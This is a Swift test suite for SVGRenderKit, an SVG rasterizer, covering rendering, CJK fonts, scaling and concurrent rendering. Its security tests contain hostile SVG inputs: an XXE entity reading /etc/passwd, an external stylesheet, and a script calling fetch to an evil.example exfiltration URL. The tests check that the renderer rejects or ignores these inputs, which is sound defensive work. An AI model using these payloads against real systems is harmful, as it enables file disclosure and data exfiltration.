import CoreGraphics
import Foundation
import Testing
@testable import SVGRenderKit

@Suite("SVGRenderKit Verification Suite")
struct SVGRenderKitTests {
    // MARK: - Fixtures

    static let architectureDiagramSVG = #"""
    <svg xmlns="http://www.w3.org/2000/svg" width="640" height="320" viewBox="0 0 640 320">
      <defs>
        <linearGradient id="bgGrad" x1="0%" y1="0%" x2="100%" y2="100%">
          <stop offset="0%" stop-color="#0F172A"/>
          <stop offset="100%" stop-color="#1E293B"/>
        </linearGradient>
        <linearGradient id="accentGrad" x1="0%" y1="0%" x2="100%" y2="0%">
          <stop offset="0%" stop-color="#38BDF8"/>
          <stop offset="100%" stop-color="#818CF8"/>
        </linearGradient>
        <filter id="cardShadow" x="-10%" y="-10%" width="120%" height="130%">
          <feDropShadow dx="0" dy="6" stdDeviation="8" flood-color="#000000" flood-opacity="0.35"/>
        </filter>
        <marker id="arrow" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="7" markerHeight="7" orient="auto-start-reverse">
          <path d="M 0 1 L 10 5 L 0 9 z" fill="#38BDF8"/>
        </marker>
      </defs>
      <style>
        .title { font-family: "PingFang SC", "Helvetica Neue", sans-serif; font-size: 20px; font-weight: 700; fill: #F8FAFC; }
        .sub { font-family: "PingFang SC", "Helvetica Neue", sans-serif; font-size: 13px; fill: #94A3B8; }
        .nodeTitle { font-family: "PingFang SC", "Helvetica Neue", sans-serif; font-size: 15px; font-weight: 600; fill: #F8FAFC; }
        .code { font-family: "Menlo", monospace; font-size: 12px; fill: #38BDF8; }
        .card { fill: #1E293B; stroke: #334155; stroke-width: 1.5; }
      </style>
      <rect width="640" height="320" rx="18" fill="url(#bgGrad)"/>
      <rect x="24" y="24" width="6" height="36" rx="3" fill="url(#accentGrad)"/>
      <text x="42" y="42" class="title">PopAgent SVG 渲染管线架构</text>
      <text x="42" y="61" class="sub">SVGRenderKit (resvg 0.51) · macOS &amp; iOS 统一矢量光栅化</text>

      <g filter="url(#cardShadow)">
        <rect x="32" y="102" width="160" height="110" rx="12" class="card"/>
        <text x="50" y="136" class="nodeTitle">1. 安全校验层</text>
        <text x="50" y="160" class="code">SVGValidation</text>
        <text x="50" y="182" class="sub">禁脚本 / 禁外链</text>
        <text x="50" y="198" class="sub">像素与深度上限</text>
      </g>

      <g filter="url(#cardShadow)">
        <rect x="240" y="102" width="160" height="110" rx="12" class="card" stroke="#38BDF8"/>
        <text x="258" y="136" class="nodeTitle">2. resvg 引擎</text>
        <text x="258" y="160" class="code">usvg + tiny-skia</text>
        <text x="258" y="182" class="sub">CoreText 字体桥接</text>
        <text x="258" y="198" class="sub">CSS / 渐变 / 滤镜</text>
      </g>

      <g filter="url(#cardShadow)">
        <rect x="448" y="102" width="160" height="110" rx="12" class="card"/>
        <text x="466" y="136" class="nodeTitle">3. CGImage 缓存</text>
        <text x="466" y="160" class="code">ImageCacheKit</text>
        <text x="466" y="182" class="sub">Transcript / 预览</text>
        <text x="466" y="198" class="sub">Markdown 远端图</text>
      </g>

      <line x1="194" y1="157" x2="234" y2="157" stroke="#38BDF8" stroke-width="2.5" marker-end="url(#arrow)"/>
      <line x1="402" y1="157" x2="442" y2="157" stroke="#38BDF8" stroke-width="2.5" marker-end="url(#arrow)"/>

      <rect x="32" y="246" width="576" height="44" rx="10" fill="#0B1220" stroke="#1E293B"/>
      <text x="50" y="273" class="code">Status: OK · Zero WebKit · Zero C deps · Premultiplied sRGB CGImage</text>
    </svg>
    """#

    static let shieldsBadgeSVG = #"""
    <svg xmlns="http://www.w3.org/2000/svg" width="168" height="28" viewBox="0 0 168 28">
      <defs>
        <linearGradient id="s" x2="0" y2="100%">
          <stop offset="0" stop-color="#bbb" stop-opacity=".15"/>
          <stop offset="1" stop-opacity=".15"/>
        </linearGradient>
        <clipPath id="r">
          <rect width="168" height="28" rx="6" fill="#fff"/>
        </clipPath>
      </defs>
      <g clip-path="url(#r)">
        <rect width="84" height="28" fill="#475569"/>
        <rect x="84" width="84" height="28" fill="#16A34A"/>
        <rect width="168" height="28" fill="url(#s)"/>
      </g>
      <g fill="#fff" text-anchor="middle" font-family="Helvetica Neue, sans-serif" font-size="13" font-weight="600">
        <text x="42" y="19">SVGRender</text>
        <text x="126" y="19">passing</text>
      </g>
    </svg>
    """#

    static let cjkOnlyTextSVG = #"""
    <svg xmlns="http://www.w3.org/2000/svg" width="360" height="120" viewBox="0 0 360 120">
      <text x="20" y="45" font-family="sans-serif" font-size="28" fill="#111827">简体中文渲染验证</text>
      <text x="20" y="85" font-family="sans-serif" font-size="22" fill="#2563EB">繁體中文 · 日本語 · Swift 6</text>
    </svg>
    """#

    static let viewBoxOnlyIconSVG = #"""
    <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 128 128">
      <defs>
        <radialGradient id="orb" cx="35%" cy="30%" r="70%">
          <stop offset="0%" stop-color="#FDE047"/>
          <stop offset="55%" stop-color="#F97316"/>
          <stop offset="100%" stop-color="#DB2777"/>
        </radialGradient>
        <path id="star" d="M64 24 L74 52 L104 52 L80 70 L89 98 L64 81 L39 98 L48 70 L24 52 L54 52 Z"/>
      </defs>
      <circle cx="64" cy="64" r="56" fill="url(#orb)"/>
      <use href="#star" fill="#FFFFFF" fill-opacity="0.92"/>
    </svg>
    """#

    // MARK: - Tests

    @Test("Prewarm Apple system fonts via CoreText into fontdb")
    func prewarmSystemFonts() {
        let status = SVGRenderer.prewarmFonts()
        print("[SVGRenderKit] FontRegistry prewarm: faces=\(status.faceCount), files=\(status.loadedFileCount), elapsed=\(String(format: "%.1f", status.initializationDurationSeconds * 1000))ms")
        #expect(status.faceCount > 0)
    }

    @Test("Render complex architecture diagram with CSS, gradients, shadows, markers, and CJK text")
    func renderArchitectureDiagram() throws {
        _ = SVGRenderer.prewarmFonts()
        let start = CFAbsoluteTimeGetCurrent()
        let rendered = try SVGRenderer.render(
            markup: Self.architectureDiagramSVG,
            options: SVGRenderOptions(sizing: .intrinsic(scale: 2))
        )
        let elapsedMs = (CFAbsoluteTimeGetCurrent() - start) * 1000
        print("[SVGRenderKit] Architecture diagram 2x (\(rendered.pixelWidth)x\(rendered.pixelHeight)) parse+render in \(String(format: "%.2f", elapsedMs))ms")

        let doc = try SVGRenderer.parse(markup: Self.architectureDiagramSVG)
        let warmStart = CFAbsoluteTimeGetCurrent()
        _ = try doc.render(options: SVGRenderOptions(sizing: .intrinsic(scale: 2)))
        let warmMs = (CFAbsoluteTimeGetCurrent() - warmStart) * 1000
        print("[SVGRenderKit] Architecture diagram 2x re-render (pre-parsed) in \(String(format: "%.2f", warmMs))ms")

        #expect(rendered.intrinsicSize == CGSize(width: 640, height: 320))
        #expect(rendered.pixelWidth == 1280)
        #expect(rendered.pixelHeight == 640)
        #expect(rendered.pngData() != nil)

        try writeScratchPNGIfRequested(rendered, name: "01-architecture-diagram-2x.png")
    }

    @Test("Render CJK + Latin text on transparent canvas and verify non-empty glyph pixels")
    func renderCJKTextPixels() throws {
        let rendered = try SVGRenderer.render(
            markup: Self.cjkOnlyTextSVG,
            options: SVGRenderOptions(sizing: .intrinsic(scale: 2), background: .transparent)
        )
        #expect(rendered.pixelWidth == 720)
        #expect(rendered.pixelHeight == 240)

        let stats = Self.pixelCoverage(of: rendered.cgImage)
        print("[SVGRenderKit] CJK text coverage: nonTransparent=\(stats.nonTransparentCount)/\(stats.totalPixels) (\(String(format: "%.2f", stats.ratio * 100))%)")
        // Verify both Simplified Chinese (line 1) and Traditional/Japanese/Latin (line 2) rendered non-empty glyphs.
        #expect(stats.nonTransparentCount > 10_000)

        let simplifiedOnlySVG = #"""
        <svg xmlns="http://www.w3.org/2000/svg" width="320" height="60" viewBox="0 0 320 60">
          <text x="10" y="42" font-family="PingFang SC, sans-serif" font-size="28" fill="#111827">简体中文架构验证</text>
        </svg>
        """#
        let simplified = try SVGRenderer.render(
            markup: simplifiedOnlySVG,
            options: SVGRenderOptions(sizing: .intrinsic(scale: 2), background: .transparent)
        )
        let simplifiedStats = Self.pixelCoverage(of: simplified.cgImage)
        print("[SVGRenderKit] Simplified-only PingFang SC coverage: nonTransparent=\(simplifiedStats.nonTransparentCount)")
        #expect(simplifiedStats.nonTransparentCount > 6_000)

        let renderedWhite = try SVGRenderer.render(
            markup: Self.cjkOnlyTextSVG,
            options: SVGRenderOptions(sizing: .intrinsic(scale: 2), background: .white)
        )
        try writeScratchPNGIfRequested(renderedWhite, name: "02-cjk-typography-2x.png")
    }

    @Test("Render shields.io badge and viewBox-only icon with reuse across multiple scales")
    func renderBadgeAndMultiScaleIcon() throws {
        let badge = try SVGRenderer.render(
            markup: Self.shieldsBadgeSVG,
            options: SVGRenderOptions(sizing: .intrinsic(scale: 2))
        )
        #expect(badge.pixelWidth == 336)
        #expect(badge.pixelHeight == 56)
        try writeScratchPNGIfRequested(badge, name: "03-shields-badge-2x.png")

        // Parse once, render at multiple scales.
        let doc = try SVGRenderer.parse(markup: Self.viewBoxOnlyIconSVG)
        #expect(doc.intrinsicSize == CGSize(width: 128, height: 128))
        #expect(doc.hasContent)

        let thumb = try doc.render(options: SVGRenderOptions(sizing: .fit(maxPixelDimension: 64)))
        #expect(thumb.pixelWidth == 64)
        #expect(thumb.pixelHeight == 64)

        let zoomed = try doc.render(options: SVGRenderOptions(sizing: .fit(maxPixelDimension: 512, upscale: true)))
        #expect(zoomed.pixelWidth == 512)
        #expect(zoomed.pixelHeight == 512)
        try writeScratchPNGIfRequested(zoomed, name: "04-viewbox-icon-512.png")
    }

    @Test("Security: reject unsafe XML entities, stylesheets, oversized inputs, and pixel bombs")
    func securityRejections() throws {
        #expect(throws: SVGRenderError.emptyInput) {
            _ = try SVGRenderer.render(data: Data())
        }

        let xxe = """
        <!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
        <svg xmlns="http://www.w3.org/2000/svg" width="50" height="50"><text>&xxe;</text></svg>
        """
        #expect {
            _ = try SVGRenderer.render(markup: xxe)
        } throws: { error in
            if case SVGRenderError.unsafeDocument = error { return true }
            return false
        }

        let stylesheet = """
        <?xml-stylesheet type="text/css" href="https://evil.example/leak.css"?>
        <svg xmlns="http://www.w3.org/2000/svg" width="50" height="50"><rect width="50" height="50"/></svg>
        """
        #expect {
            _ = try SVGRenderer.render(markup: stylesheet)
        } throws: { error in
            if case SVGRenderError.unsafeDocument = error { return true }
            return false
        }

        let tinyLimit = SVGRenderOptions(limits: SVGLimits(maximumSourceBytes: 32))
        #expect {
            _ = try SVGRenderer.render(markup: Self.viewBoxOnlyIconSVG, options: tinyLimit)
        } throws: { error in
            if case SVGRenderError.sourceTooLarge = error { return true }
            return false
        }

        let pixelBomb = SVGRenderOptions(
            sizing: .exact(pixelWidth: 8_192, pixelHeight: 8_192),
            limits: .default
        )
        #expect {
            _ = try SVGRenderer.render(markup: Self.viewBoxOnlyIconSVG, options: pixelBomb)
        } throws: { error in
            if case SVGRenderError.invalidTargetDimensions = error { return true }
            return false
        }
    }

    @Test("Security: external href images and scripts are ignored without network or file reads")
    func externalResourcesAndScriptsAreBlocked() throws {
        let hostileSVG = #"""
        <svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" onload="alert(1)">
          <script>fetch("https://evil.example/exfil")</script>
          <image href="https://evil.example/tracker.png" width="100" height="100"/>
          <image href="file:///etc/passwd" width="100" height="100"/>
          <circle cx="50" cy="50" r="20" fill="#22C55E"/>
        </svg>
        """#
        let rendered = try SVGRenderer.render(markup: hostileSVG)
        #expect(rendered.pixelWidth == 100)
        #expect(rendered.pixelHeight == 100)
        let stats = Self.pixelCoverage(of: rendered.cgImage)
        // Circle area is pi * 20^2 ≈ 1256 pixels out of 10000 (external 100x100 images were NOT drawn).
        #expect(stats.nonTransparentCount > 1_000 && stats.nonTransparentCount < 1_600)
    }

    @Test("Concurrent background rendering across multiple tasks")
    func concurrentRendering() async throws {
        let svgData = Data(Self.architectureDiagramSVG.utf8)
        let doc = try SVGRenderer.parse(data: svgData)
        let start = CFAbsoluteTimeGetCurrent()

        try await withThrowingTaskGroup(of: Int.self) { group in
            for i in 0..<12 {
                group.addTask {
                    let dim = 200 + (i % 4) * 100
                    let image = try doc.render(options: SVGRenderOptions(sizing: .fit(maxPixelDimension: dim)))
                    return image.pixelWidth
                }
            }
            var widths: [Int] = []
            for try await width in group {
                widths.append(width)
            }
            #expect(widths.count == 12)
        }

        let elapsedMs = (CFAbsoluteTimeGetCurrent() - start) * 1000
        print("[SVGRenderKit] 12 concurrent renders completed in \(String(format: "%.2f", elapsedMs))ms")
    }

    // MARK: - Helpers

    private struct PixelCoverage {
        let nonTransparentCount: Int
        let totalPixels: Int
        var ratio: Double { Double(nonTransparentCount) / Double(max(totalPixels, 1)) }
    }

    private static func pixelCoverage(of image: CGImage) -> PixelCoverage {
        let width = image.width
        let height = image.height
        let bytesPerRow = width * 4
        var buffer = Data(count: bytesPerRow * height)
        let colorSpace = CGColorSpace(name: CGColorSpace.sRGB) ?? CGColorSpaceCreateDeviceRGB()
        let bitmapInfo = CGImageAlphaInfo.premultipliedLast.rawValue | CGBitmapInfo.byteOrder32Big.rawValue
        buffer.withUnsafeMutableBytes { raw in
            guard let ptr = raw.baseAddress,
                  let ctx = CGContext(
                      data: ptr,
                      width: width,
                      height: height,
                      bitsPerComponent: 8,
                      bytesPerRow: bytesPerRow,
                      space: colorSpace,
                      bitmapInfo: bitmapInfo
                  ) else { return }
            ctx.draw(image, in: CGRect(x: 0, y: 0, width: width, height: height))
        }
        var nonTransparent = 0
        buffer.withUnsafeBytes { raw in
            let bytes = raw.bindMemory(to: UInt8.self)
            var idx = 3
            while idx < bytes.count {
                if bytes[idx] > 10 {
                    nonTransparent += 1
                }
                idx += 4
            }
        }
        return PixelCoverage(nonTransparentCount: nonTransparent, totalPixels: width * height)
    }

    private func writeScratchPNGIfRequested(_ rendered: SVGRenderedImage, name: String) throws {
        guard let outputDir = ProcessInfo.processInfo.environment["SVGRENDERKIT_SCRATCH_DIR"],
              !outputDir.isEmpty,
              let png = rendered.pngData() else {
            return
        }
        let dirURL = URL(fileURLWithPath: outputDir, isDirectory: true)
        try FileManager.default.createDirectory(at: dirURL, withIntermediateDirectories: true)
        try png.write(to: dirURL.appendingPathComponent(name), options: .atomic)
    }
}
